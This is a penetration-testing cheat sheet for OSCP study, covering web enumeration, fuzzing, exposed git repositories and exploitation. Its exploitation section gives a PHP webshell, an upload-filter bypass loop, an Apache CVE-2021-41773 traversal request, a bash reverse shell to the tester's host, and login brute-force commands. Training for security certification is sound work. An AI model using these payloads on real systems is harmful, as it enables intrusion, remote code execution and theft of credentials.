# OSCP Cheat Sheet

Commands and methodology notes, organized by attack phase.
Variables used in the examples:

```bash
export IP=10.10.10.10        # target
export URL=http://$IP        # web base URL
export LHOST=10.10.14.5      # my Kali
```

## Contents

1. [Methodology](#1-methodology)
2. [Toolbox](#2-toolbox)
   - 2.1 [Raw HTTP with curl](#21-raw-http-with-curl)
   - 2.2 [Burp Suite](#22-burp-suite)
   - 2.3 [Wordlists](#23-wordlists)
3. [Enumeration](#3-enumeration)
   - 3.1 [Web](#31-web)
     - 3.1.1 [Fingerprinting](#311-fingerprinting)
     - 3.1.2 [SPA vs MPA](#312-spa-vs-mpa)
     - 3.1.3 [Paths and files](#313-paths-and-files)
     - 3.1.4 [Source code leaks: exposed .git](#314-source-code-leaks-exposed-git)
     - 3.1.5 [Virtual hosts](#315-virtual-hosts)
     - 3.1.6 [IDs and hidden parameters](#316-ids-and-hidden-parameters)
     - 3.1.7 [Breaking input on purpose (verbose errors)](#317-breaking-input-on-purpose-verbose-errors)
     - 3.1.8 [Client-side secrets](#318-client-side-secrets)
     - 3.1.9 [Leftover files](#319-leftover-files)
4. [Exploitation](#4-exploitation)
   - 4.1 [Public exploits for known versions](#41-public-exploits-for-known-versions)
   - 4.2 [Path traversal](#42-path-traversal)
   - 4.3 [Login brute force](#43-login-brute-force)
   - 4.4 [Bypassing IP-based restrictions](#44-bypassing-ip-based-restrictions)
   - 4.5 [File upload](#45-file-upload)
5. [Loot and credentials](#5-loot-and-credentials)
6. [Gotchas that already got me](#6-gotchas-that-already-got-me)
   - 6.1 [HTTP and curl](#61-http-and-curl)
   - 6.2 [Fuzzing](#62-fuzzing)
   - 6.3 [Exploits and loot](#63-exploits-and-loot)

---

## 1. Methodology

1. **Recon first, exploit later.** Write down everything you see (headers, paths, versions).
   Quick notes without leaving the terminal (add to `~/.zshrc`): `n() { echo "$(date +%H:%M) $*" >> ~/notes.md; }` → `n "found /api, key in config.php.save"` (quote anything with `&`, `?`, `$`). Keep an **"unused leads"** list: when stuck, the answer is usually there.
2. Browse the site like a normal user with Burp capturing.
3. Identify the tech stack (backend, framework, frontend) → look up CVEs for that version.
4. SPA? Read the JS: endpoints, API routes, secrets.
5. Fuzzing: paths → extensions/backups → vhosts → parameters.
6. Every new finding (path, vhost, credential) = **enumerate again** from there.

---

## 2. Toolbox

### 2.1 Raw HTTP with curl

```bash
curl -i $URL                          # headers + body
curl -I $URL                          # headers only (HEAD)
curl -v $URL                          # full exchange (request and response)
curl -X OPTIONS -i $URL/path          # which verbs it accepts (check the Allow header)
curl -X POST -d 'user=a&pass=b' $URL/login
curl -X POST -H 'Content-Type: application/json' -d '{"user":"a"}' $URL/api/login
curl -i $URL/api/export -H 'X-Api-Key: KEY' -H 'Content-Type: application/json' -d '{"format":"csv"}'  # full POST: -d implies POST, + headers + body
curl -b 'session=abc123' $URL/panel   # send a cookie
curl -c cookies.txt -b cookies.txt ...  # save and reuse cookies
curl -H 'Host: admin.target.local' $URL  # switch vhost
curl -L $URL                          # follow redirects
curl -k https://$IP                   # ignore the certificate
curl -k -o loot.zip $URL/backup.zip   # download to a file (-O keeps the remote name)
curl -x http://127.0.0.1:8080 $URL    # go through Burp
curl --path-as-is $URL/a/../b         # send ../ as-is (curl normally "cleans" it)
curl -s $URL/login | grep -iE '<form|<input'   # method, action and field names before posting
curl -F 'file=@shell.php' -b 'session=abc' $URL/upload   # multipart upload; "file" = the <input type=file name=...>
curl -F 'file=@s.pht;type=image/gif;filename=x.pht' $URL/upload  # lie about Content-Type / filename
curl -G $URL/s.php --data-urlencode 'cmd=ls -la /'       # GET param, spaces/symbols encoded for you
```

URL anatomy: `/path?param1=a&param2=b` — before `?` = path, after = parameters, `&` joins them.
GET puts params in the URL; POST puts them in the body (`-d`), labelled by `Content-Type`.

Status codes that matter:

| Code | What it means for me |
|---|---|
| 200 | It exists and I can see it |
| 301/302 | Redirect: check where it goes (`Location`) |
| 400 | Bad request: the server read my input and didn't like it (often = known param, bad value) |
| 401 | Asks for authentication |
| 403 | **Exists** but I'm not allowed → note it and come back |
| 404 | Doesn't exist (or pretends not to: compare sizes) |
| 405 | The resource exists, the **verb** doesn't → try others (`Allow`) |
| 500 | I broke it: read the error, it often leaks tech/paths |

`Set-Cookie` = server → me (in the response). `Cookie` = me → server (in every request after). Coat-check ticket: they hand it to you, you show it back.

Cookie flags: `HttpOnly` (JS can't read it → XSS can't steal it), `Secure` (HTTPS only), `SameSite` (CSRF).

### 2.2 Burp Suite

| Tool | What for |
|---|---|
| Proxy → HTTP history | See everything the site does |
| Repeater (`Ctrl+R`) | Edit and resend a request by hand |
| Intruder (`Ctrl+I`) | Fuzzing/brute force on a `§x§` position |
| Decoder | Base64, URL, hex... |
| Comparer | Diff two responses |

Burp listens on 8080: run local test apps on another port.

### 2.3 Wordlists

| Use | Path on Kali |
|---|---|
| Paths (fast) | `/usr/share/wordlists/dirb/common.txt` |
| Paths (big) | `/usr/share/wordlists/dirb/big.txt` |
| Paths (medium) | `/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt` |
| Paths (Spanish) | `/usr/share/wordlists/dirb/spanish.txt` |
| Files | `/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt` |
| Subdomains/vhosts | `/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` |
| Parameters | `/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt` |
| Usernames | `/usr/share/seclists/Usernames/top-usernames-shortlist.txt` |
| Passwords | `/usr/share/wordlists/rockyou.txt` |

---

## 3. Enumeration

### 3.1 Web

#### 3.1.1 Fingerprinting

```bash
curl -I $URL                    # Server, X-Powered-By, Set-Cookie
whatweb $URL
nikto -h $URL
nuclei -u $URL
```

| Clue | Likely backend |
|---|---|
| `PHPSESSID`, `.php` | PHP |
| `ASP.NET_SessionId`, `.aspx`, `X-AspNet-Version`, `__VIEWSTATE` | ASP.NET |
| `JSESSIONID`, `.jsp`, `.do`, Tomcat error page | Java |
| `X-Powered-By: Express`, `connect.sid` | Node.js |
| `csrftoken` + `sessionid`, yellow debug page | Python (Django) |
| `_session_id`, `.erb` | Ruby (Rails) |

Trick: trigger an **error** (weird path, wrongly typed parameter) — the error page gives away the framework.
An exact version in `Server` → go to [4.1](#41-public-exploits-for-known-versions).

Always read the page source (`Ctrl+U`): developer comments leak params, paths, credentials.

**HTTPS? Read the certificate** — it names hosts and the organisation (base domain → vhost fuzzing):

```bash
openssl s_client -connect $IP:443 </dev/null 2>/dev/null | openssl x509 -noout -subject -ext subjectAltName
```

Self-signed cert → internal/test box. Remember `-k` in `curl`/`ffuf`. Only 443 open → don't waste time on `http://`; both open → they can be **different sites**.

#### 3.1.2 SPA vs MPA

- **MPA**: the server sends ready-made HTML. `Ctrl+U` = what you see.
- **SPA**: you get an almost empty HTML + a JS bundle that pulls data from an API. `Ctrl+U` ≠ DOM (Elements).
- In an SPA **the JS is the treasure map**: search Sources for `/api/`, `fetch(`, `axios`, `token`, `key`, `admin`.
- Where to fuzz: in an SPA almost any path returns the same `index.html` (200) → fuzz the **API**, not the frontend routes.

#### 3.1.3 Paths and files

```bash
# paths
ffuf -u $URL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
gobuster dir -u $URL -w /usr/share/wordlists/dirb/common.txt

# files with extensions
ffuf -u $URL/FUZZ -w raft-medium-files.txt -e .php,.txt,.bak,.old,.zip
gobuster dir -u $URL -w common.txt -x php,txt,bak

# recursive
ffuf -u $URL/FUZZ -w list.txt -recursion -recursion-depth 2
# -recursion only digs into hits that REDIRECT to "path/" (301). Server answers 200 with no slash? add:
ffuf -u $URL/FUZZ -w list.txt -recursion -recursion-depth 3 -recursion-strategy greedy
```

If one wordlist finds nothing, **switch lists** (`common.txt`, `raft-*`, `directory-list-2.3-medium.txt`) — none has every word.

Filtering noise (when everything returns 200 or the 404 is fake):

```bash
-mc 200,301,302,403      # show only these codes
-mc all                  # show every code (default matcher hides 400, 404, 429...)
-fc 404                  # hide a code
-fs 1234                 # hide by size (the "fake 404" size)
-fw 12 / -fl 5           # hide by word / line count
```

Several filters = hidden if it matches **any** of them.

**Backups** — always try them on files you found (`index.php`, `config.php`...):
`.bak` `.old` `.orig` `.save` `.swp` `~` `.zip` `.tar.gz` `.sql` `.txt` `.copy`

```bash
ffuf -u $URL/config.phpFUZZ -w <(printf '%s\n' .bak .old .orig .save .swp '~' .txt) -fw <soft404_words>
```
(`printf` items are separated by **spaces only**: a comma becomes part of the word.)

**APIs:** the root (`/api`) usually says nothing → fuzz **inside** (`/api/FUZZ`). If the API gives a real 404 while the rest of the site has a soft 404, switch filters per zone: `-mc all -fc 404`. `robots.txt` `Disallow:` = "please don't look here" → look there.

Files I always check: `robots.txt`, `sitemap.xml`, `.git/`, `.env`, `backup/`, `/admin`.

#### 3.1.4 Source code leaks: exposed .git

Confirm with a file every repo has, then dump the whole history:

```bash
curl -i $URL/.git/HEAD                 # 200 + "ref: refs/heads/..." = exposed (works even with listing off)
pipx install git-dumper                # not in Kali apt
git-dumper $URL/.git/ ./repo && cd repo
git log --oneline --all                # --all: other branches hide secrets too
git branch -a
git show <hash>                        # red "-" = removed, green "+" = added
git log -p --all | grep -iE 'pass|key|token|secret'
```

Read commit messages like a detective: "fix: move credentials…" points at the commit *before* it. Deleted ≠ gone.
Big repos: let a scanner do the first pass.

```bash
gitleaks git ./repo -v                 # whole history
trufflehog git file://./repo           # VERIFIES keys against the real service → only if the rules of engagement allow it
trufflehog git file://./repo --no-verification
trufflehog filesystem /path            # already on a box: scan folders, not just repos
```

Scanners catch machine-looking secrets (`ghp_…`, `AKIA…`). Human passwords (`Winter2024!`) slip through → still read `git log -p` yourself.

#### 3.1.5 Virtual hosts

One server (same IP) serves different sites depending on the `Host` header.

```bash
ffuf -u $URL -H 'Host: FUZZ.target.local' \
     -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <default_size>
gobuster vhost -u http://target.local -w subdomains.txt --append-domain

echo "$IP admin.target.local" | sudo tee -a /etc/hosts   # only to browse what you found
```

First check the size of the "default" response (a made-up vhost) and filter it with `-fs`.
Often that default is a **302 redirect to the main domain** (`Location:`), same size every time. Know *what* you filter, not just the number.
HTTPS: add `-k`. In `-u` put an address my box can reach (IP or a name already in `/etc/hosts`); `FUZZ` goes **only** in the `Host` header.

Environment names to expect: `dev`, `test`, `pre`/`preprod`, `staging`, `uat`, `qa` → production is `prod`/`pro`. Found `pro.`? Look for its siblings.
Every vhost found → add it to `/etc/hosts` and **enumerate from scratch** (`dev`/`staging` are the least protected).

`/etc/hosts` = one line per IP: `IP name1 name2 ...` (first match wins).

```bash
echo "10.10.10.5 target.local dev.target.local" | sudo tee -a /etc/hosts   # several names, same IP
grep target.local /etc/hosts                       # check what is already there
getent hosts dev.target.local                      # does my box resolve it now?
sudo sed -i '/target.local/d' /etc/hosts           # clean up when the box is done
```

- When to add an entry: the server **redirects to a name** (`Location: http://target.local/`), the page/cert/source **mentions a name**, or vhost fuzzing **finds one**. Not before.
- A stale entry from an old box (same name, old IP) = "site down" for no reason → check `/etc/hosts` first.
- `curl` without touching `/etc/hosts`: `curl --resolve target.local:443:$IP https://target.local/` (or `-H 'Host: ...'` for plain HTTP).

#### 3.1.6 IDs and hidden parameters

```bash
# IDs: copy the real FORMAT (leading zeros)
seq -w 0001 0500 > ids.txt
ffuf -u $URL/invoice?id=FUZZ -w ids.txt -fc 404

# hidden parameters (GET) — keep the real params, -mc all so 400s aren't hidden
ffuf -u "$URL/page?id=1&FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mc all -fs <size>
# repeat with another value (test, true): some params only react to one type
arjun -u "$URL/page?id=1"     # same idea, automated

# hidden parameters in the body: form, then JSON (ffuf does NOT set Content-Type for you)
ffuf -u $URL/api -X POST -d 'FUZZ=test' -H 'Content-Type: application/x-www-form-urlencoded' -w burp-parameter-names.txt -fs <size>
ffuf -u $URL/api -X POST -d '{"FUZZ":"test"}' -H 'Content-Type: application/json' -w burp-parameter-names.txt -fs <size>
```

Two steps: **1) the name** (any value; you only want the response to *change*, an error counts) → **2) the value**:
read the error first, then guess from the name (`debug`/`is_*` → boolean, `file`/`path` → LFI, `url`/`next` → SSRF/redirect, `cmd` → command injection), then fuzz a short list:

```bash
printf '%s\n' true false 1 0 yes no on off admin test ../../etc/passwd > values.txt
ffuf -u "$URL/page?id=1&param=FUZZ" -w values.txt -mc all
```

#### 3.1.7 Breaking input on purpose (verbose errors)

Feed every parameter something it does **not** expect and read the whole answer. A `500` with a stack trace = debug mode left on.

```bash
# expected a number? give it text, a quote, nothing, an array
curl -si "$URL/item?id=1"          # baseline
curl -si "$URL/item?id=abc"
curl -si "$URL/item?id='"
curl -si "$URL/item?id="
curl -si "$URL/item?id[]=1"
curl -si "$URL/item"               # parameter missing
curl -si -X PUT "$URL/item"        # unexpected method
curl -si -X POST "$URL/api" -H 'Content-Type: application/json' -d '{"id":'   # broken JSON
```

What to grab from the trace:

- **Paths** (`/var/www/app/routes.py`) → real webroot, file names for LFI later.
- **The query** (`SELECT ... WHERE id = '...'`) → your input lands in SQL = SQL injection candidate.
- **Environment variables / config** (`APP_TOKEN`, `DB_PASS`, internal URLs) → loot, reuse it.
- **Framework + version** (`Werkzeug`, Django, Laravel, Spring) → public exploits. `Werkzeug` debug → check `/console`.

#### 3.1.8 Client-side secrets

Everything the browser downloads, I can read.

- **HTML** (`Ctrl+U`, not Inspect: Inspect shows the live DOM): comments, `type="hidden"` inputs, `data-*` attributes, inline state (`window.__STATE__`).
- **Route map in one line:**

```bash
curl -s $URL | grep -oE '(href|src|action)="[^"]+"' | sort -u
curl -s $URL | html2text            # readable text (or: lynx -dump)
```

- **JS bundles:** beautify, then grep.

```bash
pipx install jsbeautifier && js-beautify app.js > app.pretty.js   # or DevTools Sources → {}
grep -oE '"/[a-zA-Z0-9_/.-]+"' app.pretty.js | sort -u            # literal routes
grep -iE 'api|token|key|secret|admin|fetch\(' app.pretty.js
echo -n 'c2VjcmV0' | base64 -d                                    # base64 = encoding, not encryption
```

  Watch concatenation: `A + "/status"` is **one** URL, built from the value of `A`.

- **Source maps:** last line of the bundle `//# sourceMappingURL=app.js.map` → same folder, same name + `.map`. It holds the original source, comments included.

```bash
curl -s $URL/static/app.js.map | jq -r '.sourcesContent[]'
```

  `webpack://` paths = webpack bundle.

Key prefixes worth knowing (verify only inside scope; an obvious key can be a decoy):

| Prefix | Service |
|---|---|
| `ghp_`, `github_pat_` | GitHub token |
| `AKIA` | AWS access key |
| `AIza` | Google API key |
| `sk_live_` | Stripe (real money) |
| `xoxb-`, `xoxp-` | Slack |

#### 3.1.9 Leftover files

**`.DS_Store`** (macOS Finder "note in the drawer", one per folder) lists file names in that folder:

```bash
curl -s -o ds $URL/.DS_Store && file ds
strings -e b ds | sort -u          # names are UTF-16 big-endian
```

Names listed there are **siblings** of `.DS_Store` (`$URL/config_old.bak`), then repeat for every sub-folder.

**`phpinfo()`** (`/info.php`, `/phpinfo.php`, `/test.php`):

```bash
curl -s $URL/info.php | html2text | grep -iE 'DOCUMENT_ROOT|disable_functions|allow_url_include|_KEY|PASS|SECRET'
```

- `DOCUMENT_ROOT` = where an uploaded file must land to execute.
- `disable_functions` = which webshell functions won't work (look for the ones they forgot).
- Environment variables = loot.

---

## 4. Exploitation

### 4.1 Public exploits for known versions

Version (from `Server`, `X-Powered-By`, error pages, footers) → search → **read** → adapt → run.

```bash
searchsploit apache 2.4.49        # offline copy of Exploit-DB
searchsploit -p 50383             # show full path (check it's the right one!)
searchsploit -m 50383             # copy it here, then READ it
```

- Never run an exploit you haven't read (random GitHub PoCs can be fake or malware).
- Public exploits hardcode defaults (paths, ports, users). If it fails, split it into pieces and test each one: does the entry path even exist? → fuzz for the real one and swap it in.

### 4.2 Path traversal

`../` = "go up one folder"; enough of them walk out of the web root to any file.
Filters that block `..` can often be beaten by encoding it (`%2e` = `.`, `%2f` = `/`).

Example — Apache 2.4.49 (CVE-2021-41773): `.%2e` passes the filter (checked before decoding). Needs an existing, accessible alias/dir as entry point (default `/cgi-bin/`):

```bash
curl -s --path-as-is "$URL/<dir>/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
```

### 4.3 Login brute force

```bash
# password only
ffuf -u $URL/login -X POST -d 'user=admin&pass=FUZZ' \
     -H 'Content-Type: application/x-www-form-urlencoded' -w pass.txt -fc 401

# user AND password (generic "invalid credentials" = no user enumeration)
ffuf -u $URL/login -X POST -d 'user=USER&pass=PASS' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt:USER \
     -w <(head -500 /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt):PASS \
     -mode clusterbomb -fc 401
```

Requests = users × passwords: start short (lockouts, noise). Try creds found elsewhere and defaults first.

### 4.4 Bypassing IP-based restrictions

**403 "internal network only"** → spoof the source IP on every request:
`-H 'X-Forwarded-For: 127.0.0.1'` (also try `10.x`, `172.16-31.x`, `192.168.x`; headers `X-Real-IP`, `X-Originating-IP`, `X-Client-IP`).

### 4.5 File upload

Goal: get the server to **execute** my file (PHP backend → webshell → RCE as `www-data`).
**Upload ≠ execute.** Two things must be true: I can request it by URL, **and** it sits in a folder where the interpreter runs.

```bash
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > s.pht       # minimal webshell with GIF magic bytes
```

| Server checks | Bypass |
|---|---|
| Extension blacklist | other executable extensions: `.phtml .pht .php5 .php7 .phar` |
| `Content-Type` | `-F 'file=@s.pht;type=image/gif'` (sent by the client = forgeable) |
| Magic bytes | start the file with `GIF89a` |
| Whitelist (`.jpg` only) | much harder: `.php.jpg` is stored but usually **not** executed |

Try every extension in one go:

```bash
for e in php php3 php4 php5 php7 phtml pht phar phps; do
  echo 'GIF89a<?php system($_GET["cmd"]); ?>' > s.$e
  echo "== .$e"; curl -s -b "$COOKIE" -F "file=@s.$e;type=image/gif" $URL/upload | html2text | head -5
done
```

Where did it land? Read the response, then look for a listing or fuzz (`/uploads`, `/media`, `/files`, `/images`).
Stored somewhere that doesn't execute? Make it error out to leak real paths (upload dir vs web root), then **traverse in the filename**:

```bash
# upload dir /var/www/storage/uploads/ → ../../ = /var/www/ → html/ = web root
curl -s -b "$COOKIE" -F 'file=@s.pht;type=image/gif;filename=../../html/s.pht' $URL/upload
```

Use it:

```bash
curl -G $URL/s.pht --data-urlencode 'cmd=id'
curl -G $URL/s.pht --data-urlencode 'cmd=find / -name "*flag*" -o -name local.txt 2>/dev/null'
nc -lvnp 4444                        # my box, then:
curl -G $URL/s.pht --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/MY_IP/4444 0>&1'"
```

User files live in `/home/<user>/`. `www-data` ≠ root → next step is privilege escalation.

---

## 5. Loot and credentials

What to note from any file, repo or dump:

- **Passwords** → try them everywhere (password reuse: SSH, panels, other users).
- **Password patterns** (`Env-Service-Year!`) → build a short candidate list.
- **API keys / tokens** (`sk_live_` = production) → critical finding.
- **Internal IPs and hostnames** → new targets (vhosts, pivoting).
- **Usernames and email format** (commit authors, `jsmith@` → first initial + surname) → guess other users.
- **`/etc/passwd`**: users with a real shell (`/bin/bash`, `/bin/sh`) = real accounts to target. Read comments too.
- **`.env` files**: where apps keep their secrets — check `/.env` and every repo.
- **Connection strings (DSN)** `postgres://user:pass@db.internal:5432/app` → user, password, internal host, port. Talk to it with its own client (`psql`, `mysql`), not `curl`. Can't reach it from outside? Note it: it's for later (pivoting, creds reuse).
- **Connection refused vs timeout**: refused = host is there, port closed; timeout = something drops the traffic (firewall / unreachable).

Downloaded something? **`file` it first** (a saved 404 page named `.zip` is still HTML).

```bash
file loot.*                            # what is it really?
unzip loot.zip                         # asks for the password (-P 'pass' leaves it in bash history)
zip2john loot.zip > zip.hash && john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt  # no password? crack it
sqlite3 app.db                         # SQLite = a single file, no server needed
  .tables                              #   list tables
  .schema users                        #   columns of a table
  SELECT * FROM users;                 #   dump it (look for user/pass/hash/role)
  .quit
```

---

## 6. Gotchas that already got me

### 6.1 HTTP and curl

- **405 ≠ doesn't exist.** The resource is there; change the verb and check `Allow`.
- **400 ≠ 401.** 400 = "I know who you are, your request is wrong"; 401 = "I don't know who you are / log in first". Got 401 without a key and 400 with it? The key was accepted (test both, servers check in different orders).
- **Browser user/pass popup = HTTP Basic auth** (`401` + `WWW-Authenticate: Basic`). No creds that fit? Note it and move on; brute force is the last resort.
- **The path never goes in `Host`.** `Host: site.lab/admin` = unknown site (usually a redirect). Path in the URL, only the name in `Host`: a `/` inside `Host` means something is wrong.
- **`quote>` / `...>` prompt** = the shell (or sqlite3) is waiting for you to close a quote / end with `;`. Ctrl+C and fix it: `'...'` closes only with `'`.
- **`Host` vs `X-Forwarded-For`.** `Host` picks *which site* you get (vhost); `X-Forwarded-For` says *who you are* (source IP, to get past IP-based filters).
- **`/etc/hosts` vs `Host`.** `/etc/hosts` tells MY box where a name lives; `Host` tells the SERVER which site. Vhost fuzzing needs only the header; add each vhost found to `/etc/hosts` to browse it.
- **Headers are `Name: value`.** `-H 'application/json'` sends nothing useful; it's `-H 'Content-Type: application/json'`.
- **JSON bodies:** `{"key": "value"}` — quoted keys, `:` not `=`, numbers with leading zeros go as strings (`"00042"`).
- **Quoting JSON in bash:** one pair of single quotes around it: `-d '{"a":"b"}'`. `''{...}''` strips the inner quotes.
- **`http://` vs `https://`.** Copy the scheme that already worked. The wrong one gives an SSL error that looks like "server down".
- **Form page ≠ form target.** The page that *shows* the form (GET) may differ from its `action=` (where the POST goes). grep the page, post to the `action`.
- **APIs talk.** Read each error (405 → `Allow`, 415 → Content-Type, 422 → missing field) and fix one thing at a time.

### 6.2 Fuzzing

- **ID format.** If IDs look like `0042`, fuzzing `42` finds nothing → `seq -w`.
- **IDs: fuzz the whole space.** 5 digits = `seq -w 00000 99999`. Pinning a prefix (`00FUZZ`) tests 1% of it. To save time, start with the range the visible IDs suggest, but if it finds nothing, run the whole space.
- **Backups.** Always try backup extensions on the files I already know.
- **Files vs backups are two steps.** First `/FUZZ` + files list + `-e .php` (what exists?), then `/known.phpFUZZ` + a short suffix list (does it have a copy?). Don't mix them.
- **Soft 404 that echoes the path.** Size changes with every request, so `-fs` fails → filter by words (`-fw`) or regex (`-fr`).
- **Never `-fc 200`** to kill a soft 404: it also hides every real page. Filter what makes the noise different, not the "good" code.
- **ffuf hides 400 by default.** A known param with a bad value often answers 400 → when hunting params use `-mc all`.
- **Path vs parameter.** `/api/FUZZ` = which pages exist; `/api?FUZZ=x` = which params a known page understands. Params can also live in the body (form/JSON): test all three.
- **Directories list ≠ files list.** `raft-*-directories` won't find `config.php`.
- **`.git` folder 404 ≠ no repo.** Ask for a file inside (`/.git/HEAD`). Dot-files also need the right list: `common.txt` has `.git/HEAD`, `raft-*-directories` doesn't.
- **`-recursion` doesn't go down** when the server answers 200 without redirecting to `path/` → `-recursion-strategy greedy`.
- **Read the error before fuzzing a value.** "format not supported: use csv or json" saves a whole fuzz run.
- **Wordlist language.** Default pages (Apache "It works!") are always English; dirs are named by whoever built the site → try `spanish.txt` etc.

### 6.3 Exploits and loot

- **Check you're reading the right exploit.** One wrong digit in the EDB id = a different exploit; use `searchsploit -p`.
- **Exploit returns 404?** Test the entry path alone before blaming the target file.
- **`git log` shows only the current branch.** Always `--all`.
- **`curl -o` saves whatever comes back** (even a 404 page) → `file loot.zip` before trying to open it.
- **SQLite ≠ MySQL.** A `.db` file opens with `sqlite3 file.db` (no server, no user); `mysql` talks to a server on 3306.
- **A secret "fixed" in history may still be live elsewhere.** Check the *current* version of every file too.
- **Upload ≠ execute.** An accepted file in a storage folder is just text. Find where it lands and whether that folder runs code.
- **Files named in a `.map` / `.DS_Store` are siblings**, not sub-folders: `app.js.map`, not `app.js/map`.
- **Secret scanners miss human passwords.** Read the diffs too.
- **Newest key ≠ live key.** A date proves nothing; test it (inside scope).
- **Recon against real targets**: check the program's scope first.
